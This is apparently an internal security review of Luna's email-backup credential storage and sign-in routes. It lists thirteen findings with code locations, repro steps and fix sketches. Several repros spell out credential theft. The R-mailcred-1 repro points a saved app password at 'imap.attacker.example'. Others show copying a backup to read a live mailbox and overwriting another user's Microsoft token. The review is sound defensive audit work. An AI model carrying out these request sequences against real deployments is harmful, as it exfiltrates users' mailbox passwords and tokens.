# Email-backup credentials and sign-in

Deep-review unit: `luna/crates/lunad/src/mailbak/auth/{password,microsoft}.rs`,
`luna/crates/lunad/src/secrets.rs`, `luna/crates/lunad/src/api/mailbak/{setup,settings}.rs`,
credential loading in `luna/crates/lunad/src/mailbak/sync.rs`, and the web sign-in
components. Read against `luna/v0.0.12` (5e8119744) and HEAD (0850cd91b). The recon
map `01-email-map.md` did not exist when this review ran; I traced the paths from the
code instead. No builds or tests were run.

The whole email-backup feature arrived in this window on branch `worktree-email-backup`
(merged as `5e9166ae7`), so almost every line below is new code. The credential store
(`secrets.rs` mail functions) came with `aea4845e3`; the API routes came with
`764a7c7ce`; the scheduler and web wizard with `dfab71209`.

Two things are true of the design as written and worth stating before the findings.
`luna/docs/email-backup/DESIGN.md:79-93` says the secret "sits in
`{data_dir}/mail-credentials/<file id>` ... so a moved or restored file opens to
Reconnect", and that "Two copies on one Luna share the id and therefore the
credential". The second sentence is correct, and it is the root of R-mailcred-1 and
R-mailcred-3: the id is stored *inside the file*, the file is ordinary user content, and
nothing in the credential path is tied to the file's drive, path or owner.

---

### R-mailcred-1: A backup's `file_id` is a bearer key to its mailbox secret

Severity: P0
Confidence: high (mechanism), medium (how often two users can both read and write)
Where: `luna/crates/lunad/src/api/mailbak/setup.rs:390-425` and `:216-273`
(`test_credential`, `/setup/test`), `:738-795` (`/setup/credentials`),
`luna/crates/lunad/src/secrets.rs:446-456` (`mail_credential_path`),
`luna/crates/lunad/src/mailbak/sync.rs:245-253` and `:338-354`; introduced by
`764a7c7ce` (merged `5e9166ae7`).

What: the credential store is one flat directory keyed by `meta.file_id`. The id is
written inside the `.lunamailbak` SQLite file, which is ordinary content that anyone
with Read can download, so a byte copy of a backup carries the key to the secret even
though it does not carry the secret. Every route that reads the file's id uses that
same global slot. `/setup/test` is the sharp edge: it takes `host`, `port`,
`username` and `trust_fingerprint` from the request body (`TestBody`,
`setup.rs:179-196`), builds the TLS policy from the body's fingerprint
(`:310-315`), and when no password is typed it falls back to the credential saved
under the file's id (`test_credential`, `:404-424`) and does a real `LOGIN` or
`AUTHENTICATE XOAUTH2` against that host (`run_test`, `:329-345`). It stores nothing,
so nothing in the file changes and nothing looks wrong afterwards.
`/setup/credentials` has the same shape: with an empty/absent password it only checks
that a credential *exists* (`:767-772`) and then writes `host`, `port`, `username`,
`security` and `cert_fingerprint` (`:778-792`); the next sync connects to that host
with the saved secret (`read_config`, `sync.rs:216-236`).

Why it matters: this turns "may read this backup" into "may take the mailbox
password". A Member who can read a shared backup (the documented way to share one)
and who can upload or copy anywhere can, in one request, make Luna send the owner's
app password -- or a freshly minted Microsoft access token for the same mailbox -- to
a server they control, pinned to their own certificate. A Member with Write on the
backup can do it without even copying. That directly defeats the stated invariant
that the secret never leaves `{data_dir}` and never travels with the file. It is
worth noting the code already knows the id is untrusted: `registry.rs:386-388` says
"the file id (which comes from a file anyone can write)".

Evidence:

- `open_file(&state, &user, &file.drive_id, &file.path, CAP_EDIT)` in
  `test_server` (`setup.rs:222`) checks capabilities on the *path the caller names*,
  then `test_credential` loads the secret by the *id inside that file*
  (`setup.rs:404-424`). Nothing compares the two.
- `run_test` uses `plan.host` and `plan.trust_fingerprint` from the body
  (`setup.rs:309-345`); the host is never compared with the file's saved `host`.
- `credentials_blocking` writes a body-supplied `host` with a saved credential
  (`setup.rs:756-792`) and `sync.rs:216-224` then reads it.
- `secrets::mail_credential_path` only rejects path separators and bad characters;
  it has no notion of an owner (`secrets.rs:446-456`).

Repro / test gap: as a user with Read on `Family/Fastmail.lunamailbak` and Upload on
`Mine/`, copy the file (WebDAV `COPY`, or the Files copy job) to
`Mine/Copy.lunamailbak`. `GET /api/v1/mailbak/status?drive_id=D&path=Mine/Copy.lunamailbak`
returns `address`, `signin` and `username`. Then
`POST /api/v1/mailbak/setup/test?drive_id=D&path=Mine/Copy.lunamailbak` with
`{"address":"<victim address>","signin":"app_password","host":"imap.attacker.example","port":993,"username":"x","trust_fingerprint":"<attacker cert thumbprint>"}`.
The attacker's IMAP server receives `LOGIN x <the victim's app password>`. The
`credentials` variant is `PUT /setup/credentials` with `{"host":"imap.attacker.example"}`
and no password, followed by `POST /sync`. There is no test that a copy of a backup
is refused a credential, none that `/setup/test` ignores a body host when it uses a
saved secret, and none that `file_id` is bound to a path. `setup.rs` has tests only
for address parsing, folder roles and error JSON; the whole credential surface of the
module is untested.

Fix sketch: bind the credential to the file it belongs to -- store `drive_id`,
`rel_path` and owner beside the secret (or a sealed record in `luna.db`) and refuse to
load it from any other path; make a copy start in `reconnect`. Independently, when a
saved credential is used, ignore `host`/`port`/`username`/`trust_fingerprint` from the
request and use only the file's saved server; changing the server must require a
fresh password. That second change alone closes the exfiltration while keeping
"Settings -> Edit server details" for a file whose password was just typed.

---

### R-mailcred-2: Factory reset leaves every mailbox password and refresh token behind

Severity: P1
Confidence: high
Where: `luna/crates/lunad/src/db.rs:629-673` (`factory_reset`),
`luna/crates/lunad/src/api/search.rs:326-384` (the reset route),
`luna/crates/lunad/src/secrets.rs:35` and `:379-398` (the credential directory);
the reset path was never extended by `aea4845e3`/`764a7c7ce`.

What: `factory_reset` deletes the rows of `luna.db`, then removes the cloud signing
seed and backup keys (`db.rs:668-671`). It never touches
`{data_dir}/mail-credentials/`, and no other code path removes that directory. The
reset route ejects the drives but leaves their files, so after a reset every
`.lunamailbak` on a stick and every 0600 secret file on the box still exist and still
match by `file_id`.

Why it matters: the route's own refusal text promises "Everyone is signed out and
backups stop. Files on your drives are not deleted." (`search.rs:344`) and the
function is documented as returning the box "to first-run state". Instead, whoever
sets the box up next and mounts the old drive gets `rebuild_from_scan` registering
each backup (`registry.rs:280-302`), the old credential is found by id
(`sync.rs:245-253`), the file's state is `ready`, and the scheduler immediately
syncs the previous owner's mailbox -- new mail, not just the archived file -- while
that password stays on hardware that is being handed on. Nobody needs a password to
trigger it; mounting the drive and waiting one tick is enough. This is the "give the
box to a friend / sell it / reinstall" case, and it is exactly the class of secret a
reset exists to erase.

Evidence: the table list in `factory_reset` contains no filesystem work except
`remove_all_cloud_secrets`; `MAIL_CREDENTIALS_DIR` appears only in `secrets.rs`;
`rebuild_inner` opens each `.lunamailbak` and registers its `file_id`
(`registry.rs:290-302`); `read_config` then loads that id's secret without any
account or owner check (`sync.rs:245-253`).

Repro / test gap: set up a backup, save a credential, `POST
/api/v1/system/factory-reset`, re-add the drive, wait for a tick; the backup is
`ready` and syncs. There is no test that a reset leaves no mail credentials (the only
reset test is `search.rs:751`, which checks the Connect choice).

Fix sketch: `fs::remove_dir_all(root.join("mail-credentials"))` in `factory_reset`
(or in the route, beside `state.drive_manager.eject`), and treat any backup found
after a reset as `reconnect` even if a secret somehow survived. Add the reset case to
the `secrets.rs` credential tests.

---

### R-mailcred-3: A copy of a backup is a working backup: a reader can pull the live mailbox

Severity: P1
Confidence: high
Where: `luna/crates/lunad/src/mailbak/registry.rs:84-101` (`register` upsert),
`luna/crates/lunad/src/mailbak/scheduler.rs:252-301` (`sync_now` registers the row),
`:510-536` (`rebuild_new` registers every `.lunamailbak` on a new drive),
`luna/crates/lunad/src/mailbak/sync.rs:199-265`.

What: because the credential is keyed by the in-file id, a byte copy of a backup on
the same Luna is not a dead archive: `POST /sync` on it registers a row
(`scheduler.rs:281-285`) and runs the sync with the original's credential. The
registry's `ON CONFLICT(file_id) DO UPDATE SET rel_path` (`registry.rs:95-99`) makes
the copy's path the single row for that id on that drive, so the original stops being
scheduled and the copy takes over. A copy placed on a newly attached drive is
registered automatically by the scan (`scheduler.rs:510-536`) and synced on the next
tick with no user action at all; the same happens to a copy on an existing drive
after a restart, because `rebuild_new` scans every drive once per process.

Why it matters: a Read grant on a backup is supposed to show the mail already in the
file; here it also hands over the live account, because the copy will fetch everything
above its own `last_uid` into a file the reader controls. The trigger is the ordinary
Files "Copy" action plus "Sync now" (or just attaching the drive), so it needs no API
crafting and leaves no trace in the original. It also silently stops the original
from being scheduled when the copy lands on the same drive; the owner sees a backup
that has quietly stopped updating.

Evidence: `sync_now` calls `registry::register(&conn, file_id, rel_path, created_by)`
before starting the job (`scheduler.rs:281-290`); `read_config` loads the credential by
id with no path check (`sync.rs:245-253`); the registry comment already says "the
newest path wins" (`registry.rs:78-83`).

Repro / test gap: copy a registered backup to another folder, open it, press "Sync
now"; new mail arrives in the copy. No test copies a backup and asserts the credential
is not reused, and the scheduler tests never exercise two rows with one id.

Fix sketch: the same path binding as R-mailcred-1. Failing that, key the registry on
`(drive_id, rel_path)` and make `register` refuse an id that is already registered at a
different path (or register the copy as paused/reconnect). The design note should then
say that a copy is a read-only archive until someone signs it in.

---

### R-mailcred-4: Deleting or trashing one copy deletes the other copy's credential

Severity: P2
Confidence: high
Where: `luna/crates/lunad/src/mailbak/registry.rs:227-235` and `:389-393`,
`luna/crates/lunad/src/api/files.rs:1554-1558`, `luna/crates/lunad/src/mailbak/registry.rs:303-316`.

What: `registry::delete` removes the credential unconditionally after deleting the
row, and `forget` calls it for every backup under a trashed path. The row is keyed by
`file_id`, so deleting *any* copy removes the one shared secret. The scan does the
same when a registered file is missing (`registry.rs:306-316`).

Why it matters: the owner of a spare copy (or anyone who can delete their own copy)
can knock the original's sign-in out at will; for Microsoft that means a full new
device-code sign-in, not just retyping a password. It also happens innocently: delete
the second copy you made last month, or lose the stick it is on while the drive is
mounted, and the backup on the other drive asks to sign in again.

Evidence: `delete` (`registry.rs:231-235`) has no "is this the last row for the id"
check; `remove_credential` (`:389-393`) is unconditional; the trash path calls
`forget` for the path (`api/files.rs:1554-1558`).

Repro / test gap: copy a backup, `POST /sync` so the copy has a row, trash the copy
through Files; the original's next sync is `needs_reconnect`. No test covers two
registry rows for one id.

Fix sketch: only call `remove_mail_credential` when no registry row on any mounted
drive references the id (or, with path binding, when the row being deleted is the one
that owns the secret).

---

### R-mailcred-5: The certificate pin cannot be saved or cleared from Settings, so a renewed certificate breaks sync with the wrong sentence

Severity: P2
Confidence: high
Where: `luna/web/src/components/files/mailbak/steps/TestStep.jsx:87-98`,
`luna/web/src/components/files/mailbak/SettingsView.jsx:63-82` and `:306-320`,
`luna/crates/lunad/src/api/mailbak/settings.rs:101-143` (`status_json`).

What: in Settings mode `TestStep` only stores the trusted fingerprint when
`modeRef.current === "wizard"` (`TestStep.jsx:94-96`), and `SettingsView`'s
`credentialsBody` never includes `trust_fingerprint` (`SettingsView.jsx:69-82`). So
"Trust this certificate" inside Settings runs a passing test with the pin and then
saves nothing. `/status` does not return `cert_fingerprint` either
(`settings.rs:127-141`), so the client cannot show or clear the pin that is already
saved. The server does accept `trust_fingerprint` on `/setup/credentials`
(`setup.rs:790-792`); no web path sends it outside the wizard.

Why it matters: a self-hosted server whose certificate is renewed is permanently
stuck. The pin no longer matches, the TLS failure maps to `cannot_reach_server`
(`tls.rs:339-342` returns `TlsError::General`, not `InvalidCertificate`, so
`handshake_error` reports "Could not reach ... Check the server address and port"),
and nothing in the app can change the pin. The person is told the address is wrong
and has no way to fix it short of deleting the backup.

Evidence: the mode guard in `run`/`perform`; the body builder; `status_json`'s keys
(`host`, `port`, `username`, `security` only).

Repro / test gap: Settings -> Test connection on a server with an untrusted cert ->
"Trust this certificate" -> test passes -> Save -> run a sync: it fails again.
`TestStep.test.jsx:57-90` covers the wizard only; `SettingsView.test.jsx:143` covers a
new app password, not a pin.

Fix sketch: carry `trust_fingerprint` in the settings draft and send it from
`credentialsBody`; return `cert_fingerprint` in `/status` (or a `trusted` flag) so the
card can clear it; give a pin mismatch its own code and sentence ("The certificate
this Luna trusted changed. Check the server and trust the new certificate.").

---

### R-mailcred-6: Reconnect saves an untested password and says "Signed in again."

Severity: P2
Confidence: high
Where: `luna/web/src/components/files/mailbak/ReconnectView.jsx:84-96`,
`luna/web/src/components/files/mailbak/steps/SignInStep.jsx:30-34`,
`luna/crates/lunad/src/api/mailbak/setup.rs:729-795`.

What: `ReconnectView` sends the form straight to `PUT /setup/credentials`. The route
saves the secret, clears `last_error_code`/`last_error_text` and unpauses
(`setup.rs:774-793`); it never connects. The view then shows the toast "Signed in
again." (`ReconnectView.jsx:88-91`). The only client-side gate is "password non-empty"
(`SignInStep.jsx:30-34`). Settings' sign-in dialog does at least render a `TestStep`,
but Save is enabled before the test passes (`SettingsView.jsx:494-500`), so the same
thing happens there.

Why it matters: the recovery flow -- shown exactly when the person has to fix a
broken sign-in -- reports success without checking the one thing that was broken. A
typo, a revoked app password, or a Fastmail Basic account looks fixed; the shell
opens; the next scheduler run (up to an hour later) silently puts the person back on
the same card. The same is true for a wrong host typed into the generic form.

Evidence: `credentials_blocking` has no `Client::connect` or `refresh` call; the only
validation is `check_security` and the empty-password filter.

Repro / test gap: in the reconnect card type a wrong app password and press Connect;
the toast says "Signed in again.". `ReconnectView.test.jsx:60-81` asserts only that
`setCredentials` was called, never that a test ran first.

Fix sketch: call `POST /setup/test` with the draft first (it stores nothing; it
already accepts a typed password and never writes it), and only call
`/setup/credentials` after it succeeds. Or make `/setup/credentials` test before it
saves and clear the problem only on success.

---

### R-mailcred-7: Reconnect overwrites the saved IMAP username with the email address

Severity: P2
Confidence: high
Where: `luna/web/src/components/files/mailbak/ReconnectView.jsx:46-56` and `:22-34`,
`luna/crates/lunad/src/api/mailbak/setup.rs:784-786`.

What: the reconnect draft is built with `username: status?.address`, `host: ""` and
`port: ""`, even though `/status` returns the saved `username`, `host` and `port`
(`settings.rs:127-141`). For a generic (`signin: "password"`) backup
`credentialsBody` sends `username`, so `/setup/credentials` writes the address over
the saved username (`clean(body.username)` at `setup.rs:784-786`). The host and port
survive only because an empty string is dropped; the person still has to retype them
to make the form valid.

Why it matters: on shared hosting the IMAP username is often not the address
(`maria`, `m1234567`, a domain-scoped login). Reconnecting with the correct password
then fails -- and fails after the username has already been overwritten, with no copy
of the old value anywhere the person can see. A working backup turns into a broken one
because someone re-entered a password.

Evidence: the draft initialiser and the `password` branch of `credentialsBody`; the
status route already returns all three fields.

Repro / test gap: save a generic backup with `username = m1234`, force
`needs_reconnect`, open the card, type the right password, Connect; the next sync
logs in as the address. `ReconnectView.test.jsx` only covers an app-password provider.

Fix sketch: seed the draft from `status.username`, `status.host` and `status.port`;
send only fields the person actually edited.

---

### R-mailcred-8: The single-use Microsoft refresh token is rotated outside the one-sync slot

Severity: P2
Confidence: medium
Where: `luna/crates/lunad/src/mailbak/auth/microsoft.rs:186-195` and `:237-274`,
`luna/crates/lunad/src/mailbak/sync.rs:348-353`,
`luna/crates/lunad/src/api/mailbak/setup.rs:329-345`,
`luna/crates/lunad/src/mailbak/scheduler.rs:91-141` (the one-sync slot).

What: every exchange with Microsoft retires the refresh token and returns a new one,
which `refresh_with` writes over the saved one. `/setup/test` does that exchange on
the blocking pool whenever Settings tests a Microsoft backup, and it is not part of
the `mailbak_sync` slot -- a scheduled or manual sync can run at the same time, and
two test clicks can run at the same time. The winner writes a valid token; the loser
presents the retired one and gets `invalid_grant`, which `classify` maps to
`TokenExpired` (`microsoft.rs:436`).

Why it matters: when the loser is the sync, `report` records `needs_reconnect` in the
file (`sync.rs:815-829`) and the scheduler stops until a person signs in again
(`scheduler.rs:485-488`). The credential on disk is perfectly good, but the backup is
stuck on the "Sign in again" card and, for Microsoft, only a new device-code sign-in
clears it. A "Test connection" click during a sync is enough to cause it. When the
loser is the test, the person is told Microsoft did not approve a sign-in it just
did.

Evidence: `sync.rs:350` and `setup.rs:332` both call `MicrosoftSignIn::refresh` with
the same saved token; nothing serialises them by file id; the token module's own
comment says the token is single-use and retired on each exchange.

Repro / test gap: with an Outlook backup, start a sync and click Test connection in
Settings at the same moment; one of the two should fail with `token_expired`. No test
runs a refresh from two threads, and no test covers `/setup/test` at all.

Fix sketch: one refresh mutex keyed by `file_id`, shared by the sync engine and
`/setup/test`; or, on `invalid_grant`, re-read the credential file and retry once if
its value changed since the exchange started.

---

### R-mailcred-9: Every Exchange Online (work) domain is routed to a personal-only sign-in

Severity: P2
Confidence: medium
Where: `luna/crates/lunad/src/mailbak/provider.rs:150-171` (the MX match),
`luna/crates/lunad/src/mailbak/auth/microsoft.rs:35-49` (`/consumers`, personal
accounts only, `0f41469dd`).

What: any MX host ending `.mail.protection.outlook.com` is mapped to the Outlook
provider and therefore to `SigninMethod::Microsoft`. The flow is hard-wired to
`login.microsoftonline.com/consumers` and an app registered "for personal Microsoft
accounts only" (`microsoft.rs:35-38`). A Microsoft 365 business/school mailbox on a
custom domain therefore gets a device code its account cannot approve. Depending on
where Microsoft refuses, the person sees "This code expired." (an `invalid_grant`
mapping) or the generic internal sentence, because `invalid_client`/tenant errors
fall through to `Refused` -> `Internal` -> "Luna ran into a problem with this email
backup." The "Not right?" fallback to generic points at `imap.<domain>` or
autoconfig and basic auth, which Exchange Online also refuses, so there is no working
path from the wizard.

Why it matters: a whole class of Outlook-hosted users (small businesses with their
own domain are the common case) can never finish setup, and the error they get names
nothing they can act on. The design's "known limits" only say the personal-account
live check is pending; the provider table advertises the work case as if it worked.

Evidence: `for_mx_host` has a single Outlook branch; `MS_CLIENT_ID`/`DEVICE_CODE_URL`
are constants; the failure path for a non-personal account lands in
`TokenOutcome::Refused` -> `internal()` (`microsoft.rs:361-369`), whose message is
redacted to the generic sentence by `MailbakError::message`.

Repro / test gap: run the wizard for `name@business.example` whose MX is
`business-example.mail.protection.outlook.com`; the Microsoft page refuses the
account. No test uses a work-account reply, and `parse_token` has no case for
`AADSTS50059`/`unauthorized_client`/tenant errors.

Fix sketch: split the MX match into consumer (`outlook.com`, `hotmail.com`) and
Exchange Online; route the latter to `provider_unsupported` with a sentence that names
the real reason until a multi-tenant app and the delegated IMAP scope exist. At
minimum, give tenant/account-type errors their own code instead of `internal`.

---

### R-mailcred-10: The device-code flow is keyed only by file id and will overwrite any file's credential

Severity: P3
Confidence: high
Where: `luna/crates/lunad/src/api/mailbak/setup.rs:470-543`
(`DEVICE_CODES`, `microsoft_start`, `microsoft_poll`), `:898-924` (`ensure_file_id`),
`luna/crates/lunad/src/mailbak/auth/microsoft.rs:197-235`.

What: the pending codes live in `HashMap<file_id, DeviceCode>` -- no user, drive or
path. `start` replaces whatever code was pending under that id, and `poll` can be
called by anyone who can produce `CAP_EDIT` on a path whose file carries the id.
Neither route checks the file's saved `signin` or its state, and `poll` calls
`ensure_file_id`, so it can mint an id in any backup. On `Done`, the new token is
stored unconditionally. So a writer on a shared backup can start a Microsoft sign-in
with their own account and have the poll replace the owner's working refresh token;
the backup then syncs the attacker's mailbox (the victim's selected folder names that
exist there), and the owner's own account is disconnected. A second user holding the
same id can also consume the pending poll, leaving the legitimate user's tab on
"This code expired."

Why it matters: cross-account data mixing and credential destruction for one shared
file. It requires Write on a shared backup, which already allows replacing a password,
so this is a lower severity than R-mailcred-1, but it is a route with no confirmation
and no state check at all.

Evidence: the map type and key; `poll`'s `ensure_file_id` and unconditional
`store` (`microsoft.rs:213-220`); `save_finish_credential` is the only place that
checks the credential kind (`setup.rs:683-695`), and the poll bypasses it.

Repro / test gap: copy a Microsoft backup, call `/setup/microsoft/start` on the copy,
approve the code with a different account, `/setup/microsoft/poll` until `done`; the
original file now holds the other account's refresh token. `setup.rs` has no tests
for either route; `microsoft.rs` tests cover the token module only.

Fix sketch: key the map by `(drive_id, path, user id)`; refuse `start`/`poll` unless
the file's `signin` is `microsoft` and its state is `setup` or `reconnect`; refuse to
overwrite an existing credential at poll time (let `finish`/`credentials` do the
commit) or require the credential's kind to match what the file says.

---

### R-mailcred-11: A read (`CAP_VIEW`) opens a zero-byte backup for writing

Severity: P3
Confidence: high
Where: `luna/crates/lunad/src/api/mailbak/mod.rs:131-139`.

What: `open_file` upgrades *any* open of a zero-byte file to a writing `Store::open`,
because that open creates the schema. It does this after checking only `cap`, so a
`GET /status` by a person with Read alone writes to the file. On a read-only drive,
or when the daemon cannot write the mount, the request fails with the generic
internal sentence instead of answering "setup". The `Wizard` also renders for a
Read-only person, and every address check then fails with "You need Write access to
change this backup." (`setup.rs:98`), rather than telling them to ask for Write the
way `ReconnectView` does.

Why it matters: a check for Read performs a write, and the failure is an unexplained
500 for the normal "someone shared a new empty backup with me" case. Small, but it is
an authorization boundary that does not say what it does.

Evidence: `let empty = std::fs::metadata(...).is_ok_and(|meta| meta.len() == 0); let
store = if empty || cap & CAP_EDIT == CAP_EDIT { Store::open(...) } else {
Store::open_readonly(...) }`.

Repro / test gap: create an empty `.lunamailbak` on a read-only mount, open it as a
Read-only user. No test covers the empty-plus-CAP_VIEW case.

Fix sketch: treat an empty file as `setup` without opening a writer for a read, or
only create the schema when the caller has `CAP_EDIT`; show the same "Ask someone with
Write access" line in the wizard.

---

### R-mailcred-12: A failed rotated-token write leaves a retired token, and the module comment says the opposite

Severity: P3
Confidence: high
Where: `luna/crates/lunad/src/mailbak/auth/microsoft.rs:186-195` and `:250-263`.

What: `refresh_with` writes the rotated token before returning the access token, which
is right. But when that write fails, Microsoft has already retired the old token and
the new one is lost; the function returns `Internal`, which `report` treats as an
ordinary failure, so the file stays `ready` and the scheduler retries after 15
minutes with a dead token before `invalid_grant` finally moves it to `reconnect`. The
module header claims a failed write "can never leave the backup holding a token
Microsoft has already retired", which is exactly what happens.

Why it matters: a full disk or a permissions problem on `{data_dir}` produces the
generic "Luna ran into a problem" toast and a wasted retry cycle, then a sign-in
prompt; it could say "sign in again" at once and stop the schedule. The comment will
mislead the next maintainer.

Evidence: `self.store(...)?` inside the `Access` arm; `report` only maps the five
credential variants (`sync.rs:798-807`); `MailbakError::Internal` is not one.

Repro / test gap: `a_token_that_cannot_be_saved_is_never_handed_out` asserts the
error but not what the file now holds or what the caller reports.

Fix sketch: map a credential-store failure during refresh to
`MailbakError::TokenExpired`/`NeedsReconnect` so the state machine asks for a new
sign-in, and correct the comment to say the access token is never handed out but the
saved token is already dead.

---

### R-mailcred-13: Password-bearing request bodies derive `Debug`, and the secret has no size cap

Severity: P3
Confidence: high
Where: `luna/crates/lunad/src/api/mailbak/setup.rs:179-196` (`TestBody`),
`:547-574` (`FinishBody`), `:708-722` (`CredentialsBody`), `:391-398`
(`save_mail_credential`).

What: all three bodies hold `password: Option<String>` (and `FinishBody` also takes
the fingerprint) under `#[derive(Debug, Deserialize)]`. Nothing logs them today, but
this is the one place where a mailbox password sits in a default-`Debug` struct in a
feature whose `Credential` type deliberately hides it (`password.rs:37-44`). The
password is also accepted at any length: the body limit bounds it, `FinishBody` writes
it to the credential file, and the next sync sends it as an IMAP literal
(`client.rs:128-134`), so a multi-megabyte "password" is stored and transmitted.

Why it matters: a future `debug!(?body)` on a rejected request would print a
password, and an oversized value makes a needlessly large credential file and IMAP
literal. Both are hygiene, not exploits.

Evidence: the three derives; `save_mail_credential` only rejects an empty secret
(`secrets.rs:384-386`); no length check anywhere on `password`.

Repro / test gap: no test asserts the bodies' `Debug` is redacted; no test sends an
oversized password.

Fix sketch: wrap the field in a small redacting type (or hand-write `Debug` for the
three bodies) and cap the secret at a sane length (a few KiB) in `finish` and
`credentials` with a plain 400.

---

## Checked and found no issue

- **Secret writing (`secrets.rs:78-113`).** The temp file is created with mode 0600
  from the first byte, with `create_new(true)` so a link planted at the temp name is
  never written through; the rename is atomic, the parent is synced, the temp is
  removed on failure, and the final chmod is a no-op on Unix because the file was
  already 0600. The folder is 0700 before the first write (`ensure_private_dir`).
- **File-id path validation (`secrets.rs:446-456`).** Empty, `..`, `/`, `.`, and
  over-64-character ids are refused for save, load and remove; a crafted `file_id`
  cannot reach `jwt_secret` or another file in the data directory. Tested at
  `secrets.rs:784-806`.
- **Secret handling in memory.** `Credential` is `Zeroizing` and has a redacting
  `Debug` (`password.rs:29-44`); `AccessToken` and `DeviceCode` hide their secrets;
  the loaded JSON buffer and the secret are zeroized (`secrets.rs:403-426`); the
  serialized body is zeroized after the write (`:391-397`).
- **Empty and corrupt credentials.** Empty secrets, unknown kinds, invalid JSON and
  empty files are refused, not treated as an empty credential (`secrets.rs:808-836`,
  `password.rs:143-161`).
- **IMAP sign-in encoding.** `LOGIN` sends both the user and the password as literals,
  so spaces, quotes and non-ASCII are safe (`client.rs:122-143`); `AUTHENTICATE
  XOAUTH2` base64-encodes the zeroizing SASL payload; neither command nor password is
  logged, and a NO logs only the server's text.
- **Microsoft token endpoint.** HTTPS with rustls and the public roots (no verifier
  override, no `danger_accept_invalid_certs`), 30 s global and 10 s connect timeouts,
  a 64 KiB reply cap, a form-encoded body (the refresh token never appears in a URL),
  `invalid_grant` mapped to `TokenExpired` -> `needs_reconnect`, local expiry checked
  before a request, and the refresh token written before the access token is returned.
  `parse_device_code`/`parse_token` refuse a body that is not one of the two shapes and
  map 429/5xx/408 to `cannot_reach_server`.
- **Route authorization.** `/status`, `/settings`, `/folders` are CAP_VIEW; `/sync`,
  `/stop`, `/setup/test`, `/setup/check-address`, `/setup/microsoft/*`,
  `/setup/finish`, `/setup/credentials` are CAP_EDIT and check it before opening the
  store. A Read-only person cannot save a credential, start or finish a Microsoft
  sign-in, or stop syncing through the API.
- **`/stop` ordering.** It removes the credential first and only then pauses; a
  removal failure is returned as an error, so the UI never claims the password is gone
  when it is not (`settings.rs:394-422`). The credential is also removed when a
  backup is deleted through the Files API (`api/files.rs:1554-1558`).
- **Wrong password and revoked token.** A refused `LOGIN` becomes the provider's own
  sentence (`AppPasswordsOff`, `YahooUseAppPassword`, `SignInRefused`) and is stored
  as `needs_reconnect`, which stops the scheduler; a revoked Microsoft token becomes
  `TokenExpired` and the same state. Tested at `sync.rs:1303-1329` and
  `microsoft.rs:833-841`.
- **App-password whitespace.** `Credential::app_password` drops display spaces but
  keeps hyphens, while `Credential::password` keeps everything; the generic provider
  uses the latter. Tested at `password.rs:99-123` and `setup.rs:1057-1067`.
- **Microsoft account binding when finishing.** `save_finish_credential` refuses to
  finish a Microsoft setup unless the saved credential is a `MicrosoftRefresh`
  (`setup.rs:683-695`), and `/setup/test` refuses a password for a Microsoft file.
- **No credential in the backup file.** The schema's `meta` keys (`schema.rs`,
  `store.rs`) contain no secret; only the opaque `file_id` is there. The fake lunad
  and contract fixtures contain placeholder values only.

## Test coverage notes

The strongest gaps, in the order they matter for this unit:

1. No test opens a second copy of a backup (or a file with a hand-made `file_id`) and
   asserts the saved credential is not used. This is the root of R-mailcred-1 and
   R-mailcred-3, and it is entirely untested.
2. `setup.rs` has no tests for `finish`, `credentials`, `microsoft_start`,
   `microsoft_poll` or `ensure_file_id`. Everything that writes a credential is
   covered only by `secrets.rs` unit tests of the helper, never through the route.
3. No factory-reset test asserts the credential directory is gone.
4. `ReconnectView.test.jsx` asserts the request body but not that a test ran first,
   nor the generic-provider username.
5. `TestStep.test.jsx` covers the wizard-mode pin only; the Settings path that drops
   it is untested.
6. Microsoft tests replay recorded replies and never exercise two concurrent
   refreshes or a work-account refusal.
